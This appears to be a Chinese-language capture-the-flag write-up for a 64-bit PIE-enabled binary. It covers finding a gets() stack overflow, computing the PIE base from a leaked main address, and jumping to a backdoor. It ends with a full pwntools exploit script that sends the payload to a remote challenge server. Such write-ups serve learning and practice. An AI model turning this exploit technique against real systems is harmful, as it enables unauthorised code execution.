---
tags:
  - 栈溢出
  - PIE防护
  - PIE基址计算
  - backdoor
  - 64位
---


![Pasted image 20251228184600.png](<../pictures/Pasted image 20251228184600.png>)
先IDA看看vuln函数，发现有gets，想都不用像，**栈溢出点**肯定就在这里。然后再checksec一下
![Pasted image 20251228184704.png](<../pictures/Pasted image 20251228184704.png>)
开了NX和PIE，说明地址随机化，可是没有fmt，先运行程序试试
![Pasted image 20251228184804.png](<../pictures/Pasted image 20251228184804.png>)
可以看到题目给了main的地址，那这就好办了，首先目标是得到PIE基址，但是基址 = main运行时地址 - offset。可是不知道offset诶。
- **这里有两种方法算PIE基址：**

1. 针对本题最简单的：题目明确给了是main函数的地址，直接在IDA中找到main函数的静态地址，即`0x126C`，然后PIE基址就等于 = main函数时运行的地址 - main在IDA中的静态基址
2. 通用算法：
		先gdb这个程序，然后info proc mappings，查看程序地址
		然后可以得到程序的起始地址（第一行最左侧）
		再用得到的函数运行时地址减去这个起始地址
		用p/x 运行时地址 - 起始地址   即可得到offset
		用  运行时地址 - offset  即可得到PIE基址

得到PIE基址就好办了，直接找到backdoor，
![Pasted image 20251228185341.png](<../pictures/Pasted image 20251228185341.png>)
这里由于在尝试的过程中，发现从起始位置0x11c9不能提权，所以选用 `0x11D1` （binsh）成功！！！
（似乎是push和mov操作会破坏构建好的栈，所以不会被运行，但是有的程序就行）

```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./pwn')
p = remote('challenge.ilovectf.cn', 30003)

p.recvuntil(b':main_addr: ')

ori = p.recvuntil(b'Do')

main = int(ori.decode().rstrip('Do'), 16)
#debug(hex(main))

offset = 0x126c
pie_base = main - offset
print(hex(pie_base))
print(hex(main))

p.recvuntil(b'Now tell me something: \n')

payload = b'A'*64 + p64(0) + p64(pie_base+0x11D1)

p.sendline(payload)

p.interactive()
```